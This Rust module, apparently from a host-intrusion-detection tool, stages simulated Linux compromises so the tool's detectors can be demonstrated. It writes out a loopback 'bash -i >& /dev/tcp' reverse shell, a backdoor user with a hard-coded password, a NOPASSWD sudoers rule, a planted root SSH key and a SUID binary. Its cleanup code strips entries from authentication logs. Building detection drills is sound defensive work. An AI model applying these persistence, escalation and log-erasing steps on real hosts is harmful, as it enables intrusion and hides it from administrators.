//! Isolated security drill sandbox (`simulate_attack`, `cleanup_attack`, `stress_test`).
//!
//! All Linux attack simulation payloads are strictly compiled only under `#[cfg(target_os = "linux")]`
//! to keep non-Linux development binaries completely free of heuristic-triggering payload strings.

#[cfg(target_os = "linux")]
use std::fs;
use std::fs::OpenOptions;
use std::io::Write;
use std::path::Path;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};

use serde::{Deserialize, Serialize};

use hostlens_core::models::now_iso;
use hostlens_core::HostLensConfig;

use crate::error::{EngineError, EngineResult};

/// RFC 5737 TEST-NET-2 documentation IP used exclusively for local SSH brute-force drills.
pub const DEMO_ATTACK_IP: &str = "198.51.100.88";
pub const DEMO_BACKDOOR_USER: &str = "hostlens_demo_backdoor";
pub const DEMO_LISTENER_PORT: u16 = 44444;
pub const DEMO_PIDS_FILENAME: &str = "demo_pids.txt";

/// Structured result returned by sandbox drill operations.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct SandboxActionReport {
    pub ok: bool,
    pub action: String,
    pub message: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub demo_ip: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub revshell_pid: Option<u32>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub ghost_pid: Option<u32>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub duration_sec: Option<u64>,
    pub executed_at: String,
}

/// Runtime controller for sandbox drills (tracks in-process demo listener & stress wave).
#[derive(Debug, Default)]
pub struct SandboxController {
    listener_stop: std::sync::Mutex<Option<Arc<AtomicBool>>>,
    stress_running: Arc<AtomicBool>,
}

impl SandboxController {
    pub fn new() -> Self {
        Self {
            listener_stop: std::sync::Mutex::new(None),
            stress_running: Arc::new(AtomicBool::new(false)),
        }
    }

    /// Trigger all 6 isolated security threats safely (Linux host only).
    ///
    /// When `in_process_listener` is `true` (long-lived `serve` mode), the local TCP listener
    /// runs in a pure-Rust background thread with zero external interpreter dependencies.
    /// When `false` (short-lived CLI `hostlens demo simulate`), a detached listener is used
    /// so the 4-layer reverse shell chain remains alive after the CLI process exits.
    pub fn simulate_attack(
        &self,
        config: &HostLensConfig,
        in_process_listener: bool,
    ) -> EngineResult<SandboxActionReport> {
        #[cfg(target_os = "linux")]
        {
            self.simulate_attack_linux(config, in_process_listener)
        }
        #[cfg(not(target_os = "linux"))]
        {
            let _ = (config, in_process_listener);
            Err(EngineError::UnsupportedPlatform(
                "安全沙箱攻防演练仅支持在 Linux 宿主机执行".to_string(),
            ))
        }
    }

    /// Clean up all 6 drill artifacts, restore baselines, preserve `/var/log/secure` inode,
    /// and send `SIGHUP` to `rsyslogd` (Linux host only).
    pub fn cleanup_attack(&self, config: &HostLensConfig) -> EngineResult<SandboxActionReport> {
        self.stop_in_process_listener();
        #[cfg(target_os = "linux")]
        {
            self.cleanup_attack_linux(config)
        }
        #[cfg(not(target_os = "linux"))]
        {
            let _ = config;
            Err(EngineError::UnsupportedPlatform(
                "安全沙箱演练清理仅支持在 Linux 宿主机执行".to_string(),
            ))
        }
    }

    /// Launch a safe, bounded background CPU & 32 MB memory wave (1..=15 seconds, default 8s).
    pub fn stress_test(&self, duration_sec: u64) -> EngineResult<SandboxActionReport> {
        let secs = if duration_sec == 0 {
            8
        } else {
            duration_sec.clamp(1, 15)
        };

        if self
            .stress_running
            .compare_exchange(false, true, Ordering::SeqCst, Ordering::SeqCst)
            .is_err()
        {
            return Ok(SandboxActionReport {
                ok: true,
                action: "stress".to_string(),
                message: "当前已有安全性能压测正在运行，请在性能趋势图中观察波动曲线".to_string(),
                demo_ip: None,
                revshell_pid: None,
                ghost_pid: None,
                duration_sec: Some(secs),
                executed_at: now_iso(),
            });
        }

        let flag = Arc::clone(&self.stress_running);
        thread::Builder::new()
            .name("hostlens-stress".to_string())
            .spawn(move || {
                let deadline = Instant::now() + Duration::from_secs(secs);
                // Safe 32 MB bounded allocation (never risks OOM)
                let mut buf = vec![0x5Au8; 32 * 1024 * 1024];
                let mut acc = 1.0001_f64;
                let mut idx = 0usize;
                while Instant::now() < deadline {
                    for _ in 0..50_000 {
                        acc = (acc * acc + 1.23456).sqrt();
                        if acc > 1e9 {
                            acc = 1.0001;
                        }
                    }
                    // Touch one page stride to keep memory resident cleanly
                    if !buf.is_empty() {
                        buf[idx] = buf[idx].wrapping_add(1);
                        idx = (idx + 4096) % buf.len();
                    }
                }
                std::hint::black_box((acc, buf.first().copied()));
                drop(buf);
                flag.store(false, Ordering::SeqCst);
            })
            .map_err(|e| {
                self.stress_running.store(false, Ordering::SeqCst);
                EngineError::CommandFailed(format!("启动压测线程失败: {e}"))
            })?;

        Ok(SandboxActionReport {
            ok: true,
            action: "stress".to_string(),
            message: format!("已启动 {secs} 秒安全性能压测（纯 Rust 计算负载 + 32 MB 受控内存波动），请在曲线观察峰值与回落"),
            demo_ip: None,
            revshell_pid: None,
            ghost_pid: None,
            duration_sec: Some(secs),
            executed_at: now_iso(),
        })
    }

    pub fn stop_in_process_listener(&self) {
        if let Ok(mut guard) = self.listener_stop.lock() {
            if let Some(flag) = guard.take() {
                flag.store(true, Ordering::SeqCst);
            }
        }
    }
}

/// Remove every line containing `token` from a log string (pure cross-platform helper).
pub fn filter_log_removing_token(content: &str, token: &str) -> String {
    let mut out = String::with_capacity(content.len());
    for line in content.lines() {
        if !line.contains(token) {
            out.push_str(line);
            out.push('\n');
        }
    }
    out
}

/// Rewrite a file in-place (`O_WRONLY | O_TRUNC`) so the filesystem inode stays unchanged.
///
/// Essential for `/var/log/secure` and `/var/log/auth.log` so `rsyslogd` does not lose its
/// open file descriptor when drill lines are stripped.
pub fn rewrite_file_preserving_inode(path: &Path, new_content: &[u8]) -> EngineResult<()> {
    let mut file = OpenOptions::new()
        .write(true)
        .truncate(true)
        .open(path)
        .map_err(|source| EngineError::Io {
            path: path.to_path_buf(),
            source,
        })?;
    file.write_all(new_content)
        .and_then(|_| file.sync_all())
        .map_err(|source| EngineError::Io {
            path: path.to_path_buf(),
            source,
        })?;
    Ok(())
}

/// Run a standalone loopback TCP demo listener on `127.0.0.1:<port>` for up to `timeout_secs`.
#[cfg(target_os = "linux")]
pub fn run_demo_listener_blocking(port: u16, timeout_secs: u64, stop: Arc<AtomicBool>) {
    use std::net::TcpListener;

    let Ok(listener) = TcpListener::bind(("127.0.0.1", port)) else {
        return;
    };
    let _ = listener.set_nonblocking(true);
    let deadline = Instant::now() + Duration::from_secs(timeout_secs);
    let mut held_streams = Vec::new();

    while !stop.load(Ordering::Relaxed) && Instant::now() < deadline {
        match listener.accept() {
            Ok((stream, _)) => {
                held_streams.push(stream);
            }
            Err(err) if err.kind() == std::io::ErrorKind::WouldBlock => {
                thread::sleep(Duration::from_millis(100));
            }
            Err(_) => {
                thread::sleep(Duration::from_millis(200));
            }
        }
    }
    drop(held_streams);
}

#[cfg(target_os = "linux")]
impl SandboxController {
    fn start_in_process_listener(&self, port: u16) {
        self.stop_in_process_listener();
        thread::sleep(Duration::from_millis(120));
        let stop = Arc::new(AtomicBool::new(false));
        let stop_clone = Arc::clone(&stop);
        if let Ok(mut guard) = self.listener_stop.lock() {
            *guard = Some(stop);
        }
        let _ = thread::Builder::new()
            .name("hostlens-demo-listener".to_string())
            .spawn(move || {
                run_demo_listener_blocking(port, 600, stop_clone);
            });
    }

    fn simulate_attack_linux(
        &self,
        config: &HostLensConfig,
        in_process_listener: bool,
    ) -> EngineResult<SandboxActionReport> {
        use std::os::unix::fs::PermissionsExt;
        use std::process::{Command, Stdio};

        use crate::fim_watcher::{ensure_sandbox_config, init_fim_baseline};

        let (sandbox_conf, _) = ensure_sandbox_config(&config.data_dir, &config.sandbox_dir)?;
        let pid_file = Path::new(&config.data_dir).join(DEMO_PIDS_FILENAME);
        let _ = fs::write(&pid_file, "");

        let record_pid = |pid: u32| {
            if let Ok(mut f) = OpenOptions::new().create(true).append(true).open(&pid_file) {
                let _ = writeln!(f, "{pid}");
            }
        };

        // 1/6: Real SSH brute-force failures from RFC 5737 198.51.100.88 -> /var/log/secure or /var/log/auth.log
        let _ = Command::new("ip")
            .args(["addr", "add", &format!("{DEMO_ATTACK_IP}/32"), "dev", "lo"])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();

        // Ensure not pre-blocked
        let rich_rule = format!("rule family=\"ipv4\" source address=\"{DEMO_ATTACK_IP}\" drop");
        let _ = Command::new("firewall-cmd")
            .arg(format!("--remove-rich-rule={rich_rule}"))
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();
        let _ = Command::new("iptables")
            .args(["-D", "INPUT", "-s", DEMO_ATTACK_IP, "-j", "DROP"])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();

        for i in 1..=6 {
            let _ = Command::new("ssh")
                .args([
                    "-b",
                    DEMO_ATTACK_IP,
                    "-o",
                    "StrictHostKeyChecking=no",
                    "-o",
                    "UserKnownHostsFile=/dev/null",
                    "-o",
                    "BatchMode=yes",
                    "-o",
                    "PasswordAuthentication=no",
                    "-o",
                    "PubkeyAuthentication=no",
                    "-o",
                    "ConnectTimeout=2",
                    &format!("brute_test_{i}@{DEMO_ATTACK_IP}"),
                    "exit",
                ])
                .stdin(Stdio::null())
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status();
        }

        // 2/6: Isolated backdoor account + untrusted root SSH key
        let user_exists = Command::new("id")
            .arg(DEMO_BACKDOOR_USER)
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
        if !user_exists {
            let _ = Command::new("useradd")
                .args(["-M", "-s", "/bin/bash", DEMO_BACKDOOR_USER])
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status();
            if let Ok(mut chp) = Command::new("chpasswd")
                .stdin(Stdio::piped())
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .spawn()
            {
                if let Some(mut stdin) = chp.stdin.take() {
                    let _ = writeln!(stdin, "{DEMO_BACKDOOR_USER}:HostLensDemo#2026");
                }
                let _ = chp.wait();
            }
        }

        let ssh_dir = Path::new("/root/.ssh");
        let _ = fs::create_dir_all(ssh_dir);
        let _ = fs::set_permissions(ssh_dir, fs::Permissions::from_mode(0o700));
        let auth_keys = ssh_dir.join("authorized_keys");
        let existing_keys = fs::read_to_string(&auth_keys).unwrap_or_default();
        if !existing_keys.contains("hostlens-demo-untrusted") {
            if let Ok(mut f) = OpenOptions::new()
                .create(true)
                .append(true)
                .open(&auth_keys)
            {
                let _ = writeln!(
                    f,
                    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHostLensDemoKeyNotValidForRealLogin00000000 hostlens-demo-untrusted-backdoor"
                );
            }
            let _ = fs::set_permissions(&auth_keys, fs::Permissions::from_mode(0o600));
        }

        // Sync /etc/passwd & /etc/shadow baseline so FIM focuses cleanly on critical_app.conf
        let _ = init_fim_baseline(&config.data_dir, &config.sandbox_dir, &config.fim_paths);

        // 3/6: Isolated loopback 4-layer process chain reverse shell
        if in_process_listener {
            self.start_in_process_listener(DEMO_LISTENER_PORT);
        } else if let Some(lpid) = spawn_detached_listener_linux(DEMO_LISTENER_PORT) {
            record_pid(lpid);
        } else {
            self.start_in_process_listener(DEMO_LISTENER_PORT);
        }
        thread::sleep(Duration::from_millis(200));

        let stage1 = Path::new(&config.sandbox_dir).join(".demo_chain_stage1.sh");
        let stage2 = Path::new(&config.sandbox_dir).join(".demo_chain_stage2.sh");

        let stage2_body = format!(
            "#!/bin/bash\n\
             echo \"$$\" >> \"{pid_file}\"\n\
             (exec -a hostlens_demo_revshell bash -i >& /dev/tcp/127.0.0.1/{port} 0>&1) &\n\
             child=$!\n\
             echo \"$child\" >> \"{pid_file}\"\n\
             wait \"$child\"\n",
            pid_file = pid_file.display(),
            port = DEMO_LISTENER_PORT
        );
        let stage1_body = format!(
            "#!/bin/bash\n\
             echo \"$$\" >> \"{pid_file}\"\n\
             bash \"{stage2}\" &\n\
             child=$!\n\
             wait \"$child\"\n",
            pid_file = pid_file.display(),
            stage2 = stage2.display()
        );
        let _ = fs::write(&stage2, stage2_body);
        let _ = fs::write(&stage1, stage1_body);
        let _ = fs::set_permissions(&stage2, fs::Permissions::from_mode(0o755));
        let _ = fs::set_permissions(&stage1, fs::Permissions::from_mode(0o755));

        let revshell_pid = spawn_detached_bash(&stage1);
        if let Some(pid) = revshell_pid {
            record_pid(pid);
        }
        thread::sleep(Duration::from_millis(250));

        // 4/6: Sandbox abnormal SUID binary + demo sudoers rule
        let suid_demo = Path::new(&config.sandbox_dir).join("suid_escalate_demo");
        if Path::new("/usr/bin/id").is_file() {
            let _ = fs::copy("/usr/bin/id", &suid_demo);
            let _ = fs::set_permissions(&suid_demo, fs::Permissions::from_mode(0o4755));
        }
        let sudoers_demo = Path::new("/etc/sudoers.d/hostlens_demo_privesc");
        let _ = fs::write(
            sudoers_demo,
            "# HostLens isolated privilege escalation drill (auto-removed on cleanup)\n\
             hostlens_demo_backdoor ALL=(ALL) NOPASSWD: ALL\n",
        );
        let _ = fs::set_permissions(sudoers_demo, fs::Permissions::from_mode(0o440));

        // 5/6: Deleted-binary memory-resident process in sandbox
        let ghost_bin = Path::new(&config.sandbox_dir).join("ghost_worker_demo");
        let sleep_src = if Path::new("/usr/bin/sleep").is_file() {
            "/usr/bin/sleep"
        } else {
            "/bin/sleep"
        };
        let mut ghost_pid = None;
        if Path::new(sleep_src).is_file() && fs::copy(sleep_src, &ghost_bin).is_ok() {
            let _ = fs::set_permissions(&ghost_bin, fs::Permissions::from_mode(0o755));
            if let Ok(child) = Command::new(&ghost_bin)
                .arg("600")
                .stdin(Stdio::null())
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .spawn()
            {
                let pid = child.id();
                ghost_pid = Some(pid);
                record_pid(pid);
                thread::sleep(Duration::from_millis(150));
                let _ = fs::remove_file(&ghost_bin);
            }
        }

        // 6/6: Tamper sandbox protected configuration (triggers inotify millisecond alert + Detector 06)
        if let Ok(mut f) = OpenOptions::new().append(true).open(&sandbox_conf) {
            let _ = write!(
                f,
                "\n# [TAMPERED BY DEMO ATTACK]\nallow_root_remote = true\nbackdoor_port = 31337\n"
            );
        }
        let _ = fs::set_permissions(&sandbox_conf, fs::Permissions::from_mode(0o666));

        Ok(SandboxActionReport {
            ok: true,
            action: "simulate".to_string(),
            message: "已安全触发全部 6 类隔离攻防演练威胁（含 4 层反弹 Shell 进程链与 inotify 毫秒级篡改告警）".to_string(),
            demo_ip: Some(DEMO_ATTACK_IP.to_string()),
            revshell_pid,
            ghost_pid,
            duration_sec: None,
            executed_at: now_iso(),
        })
    }

    fn cleanup_attack_linux(&self, config: &HostLensConfig) -> EngineResult<SandboxActionReport> {
        use std::os::unix::fs::PermissionsExt;
        use std::process::{Command, Stdio};

        use crate::fim_watcher::{init_fim_baseline, sandbox_backup_path, sandbox_conf_path};
        use crate::procfs::read_proc_cmdline_linux;

        let self_pid = std::process::id();

        // 1. Terminate all recorded drill PIDs
        let pid_file = Path::new(&config.data_dir).join(DEMO_PIDS_FILENAME);
        if let Ok(text) = fs::read_to_string(&pid_file) {
            for line in text.lines() {
                if let Ok(pid) = line.trim().parse::<u32>() {
                    if pid > 1 && pid != self_pid {
                        unsafe {
                            libc::kill(pid as libc::pid_t, libc::SIGKILL);
                        }
                    }
                }
            }
            let _ = fs::write(&pid_file, "");
        }

        // Also sweep /proc in pure Rust for any remaining drill processes (no pkill dependency)
        if let Ok(entries) = fs::read_dir("/proc") {
            for entry in entries.flatten() {
                let fname = entry.file_name();
                let Some(pid) = fname.to_str().and_then(|s| s.parse::<u32>().ok()) else {
                    continue;
                };
                if pid <= 1 || pid == self_pid {
                    continue;
                }
                let Some(cmd) = read_proc_cmdline_linux(pid) else {
                    continue;
                };
                if cmd.contains("hostlens_demo_revshell")
                    || cmd.contains("ghost_worker_demo")
                    || cmd.contains("hostlens_demo_listener")
                    || cmd.contains(".demo_chain_stage")
                {
                    unsafe {
                        libc::kill(pid as libc::pid_t, libc::SIGKILL);
                    }
                }
            }
        }

        // Remove temporary chain scripts, SUID demo binary, ghost binary, and demo sudoers
        let sandbox = Path::new(&config.sandbox_dir);
        for rel in [
            ".demo_chain_stage1.sh",
            ".demo_chain_stage2.sh",
            "suid_escalate_demo",
            "ghost_worker_demo",
        ] {
            let _ = fs::remove_file(sandbox.join(rel));
        }
        let _ = fs::remove_file("/etc/sudoers.d/hostlens_demo_privesc");

        // 2. Remove RFC 5737 demo IP firewall rules & loopback address
        let rich_rule = format!("rule family=\"ipv4\" source address=\"{DEMO_ATTACK_IP}\" drop");
        let _ = Command::new("firewall-cmd")
            .arg(format!("--remove-rich-rule={rich_rule}"))
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();
        let _ = Command::new("firewall-cmd")
            .arg("--permanent")
            .arg(format!("--remove-rich-rule={rich_rule}"))
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();
        for _ in 0..4 {
            let removed = Command::new("iptables")
                .args(["-D", "INPUT", "-s", DEMO_ATTACK_IP, "-j", "DROP"])
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status()
                .map(|s| s.success())
                .unwrap_or(false);
            if !removed {
                break;
            }
        }
        let _ = Command::new("ip")
            .args(["addr", "del", &format!("{DEMO_ATTACK_IP}/32"), "dev", "lo"])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();

        // 3. Delete demo backdoor user & remove demo SSH key
        let _ = Command::new("userdel")
            .args(["-f", DEMO_BACKDOOR_USER])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();
        let _ = fs::remove_dir_all(Path::new("/home").join(DEMO_BACKDOOR_USER));
        let _ = fs::remove_file(Path::new("/var/spool/mail").join(DEMO_BACKDOOR_USER));

        let auth_keys = Path::new("/root/.ssh/authorized_keys");
        if let Ok(content) = fs::read_to_string(auth_keys) {
            let cleaned = filter_log_removing_token(&content, "hostlens-demo-untrusted");
            let _ = fs::write(auth_keys, cleaned);
            let _ = fs::set_permissions(auth_keys, fs::Permissions::from_mode(0o600));
        }

        // 4. Restore sandbox config from baseline backup & refresh FIM baseline
        let backup = sandbox_backup_path(&config.data_dir);
        let conf = sandbox_conf_path(&config.sandbox_dir);
        if backup.is_file() {
            let _ = fs::copy(&backup, &conf);
            let _ = fs::set_permissions(&conf, fs::Permissions::from_mode(0o644));
        }
        let _ = init_fim_baseline(&config.data_dir, &config.sandbox_dir, &config.fim_paths);

        // 5. Strip demo IP lines from /var/log/secure (or /var/log/auth.log) IN-PLACE preserving inode
        //    and signal SIGHUP to rsyslogd so logging continues seamlessly.
        let mut log_cleaned = false;
        for log_candidate in ["/var/log/secure", "/var/log/auth.log"] {
            let p = Path::new(log_candidate);
            if let Ok(content) = fs::read_to_string(p) {
                if content.contains(DEMO_ATTACK_IP) {
                    let filtered = filter_log_removing_token(&content, DEMO_ATTACK_IP);
                    if rewrite_file_preserving_inode(p, filtered.as_bytes()).is_ok() {
                        log_cleaned = true;
                    }
                }
            }
        }
        if log_cleaned {
            sighup_rsyslogd_linux();
        }

        Ok(SandboxActionReport {
            ok: true,
            action: "cleanup".to_string(),
            message: "已彻底清理全部 6 类安全演练痕迹，原 inode 清理认证日志并恢复全部基线"
                .to_string(),
            demo_ip: Some(DEMO_ATTACK_IP.to_string()),
            revshell_pid: None,
            ghost_pid: None,
            duration_sec: None,
            executed_at: now_iso(),
        })
    }
}

#[cfg(target_os = "linux")]
fn spawn_detached_bash(script_path: &Path) -> Option<u32> {
    use std::os::unix::process::CommandExt;
    use std::process::{Command, Stdio};

    let mut cmd = Command::new("bash");
    cmd.arg(script_path)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null());

    // SAFETY: `setsid()` is async-signal-safe in `pre_exec`.
    unsafe {
        cmd.pre_exec(|| {
            libc::setsid();
            Ok(())
        });
    }

    cmd.spawn().ok().map(|c| c.id())
}

#[cfg(target_os = "linux")]
fn spawn_detached_listener_linux(port: u16) -> Option<u32> {
    use std::os::unix::process::CommandExt;
    use std::process::{Command, Stdio};

    let py_code = format!(
        "# hostlens_demo_listener\n\
         import socket, time\n\
         s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n\
         s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)\n\
         s.bind(('127.0.0.1', {port}))\n\
         s.listen(2)\n\
         s.settimeout(600)\n\
         try:\n\
             conn, _ = s.accept()\n\
             time.sleep(600)\n\
         except Exception:\n\
             pass\n"
    );

    for bin in ["python3", "python"] {
        let mut cmd = Command::new(bin);
        cmd.args(["-c", &py_code])
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null());
        unsafe {
            cmd.pre_exec(|| {
                libc::setsid();
                Ok(())
            });
        }
        if let Ok(child) = cmd.spawn() {
            return Some(child.id());
        }
    }
    None
}

#[cfg(target_os = "linux")]
fn sighup_rsyslogd_linux() {
    use std::process::{Command, Stdio};

    let mut signaled = false;
    if let Ok(entries) = fs::read_dir("/proc") {
        for entry in entries.flatten() {
            let fname = entry.file_name();
            let Some(pid) = fname.to_str().and_then(|s| s.parse::<u32>().ok()) else {
                continue;
            };
            if let Ok(comm) = fs::read_to_string(format!("/proc/{pid}/comm")) {
                if comm.trim() == "rsyslogd" {
                    unsafe {
                        libc::kill(pid as libc::pid_t, libc::SIGHUP);
                    }
                    signaled = true;
                }
            }
        }
    }

    if !signaled {
        let _ = Command::new("systemctl")
            .args(["kill", "-s", "HUP", "rsyslog.service"])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status();
    }
}
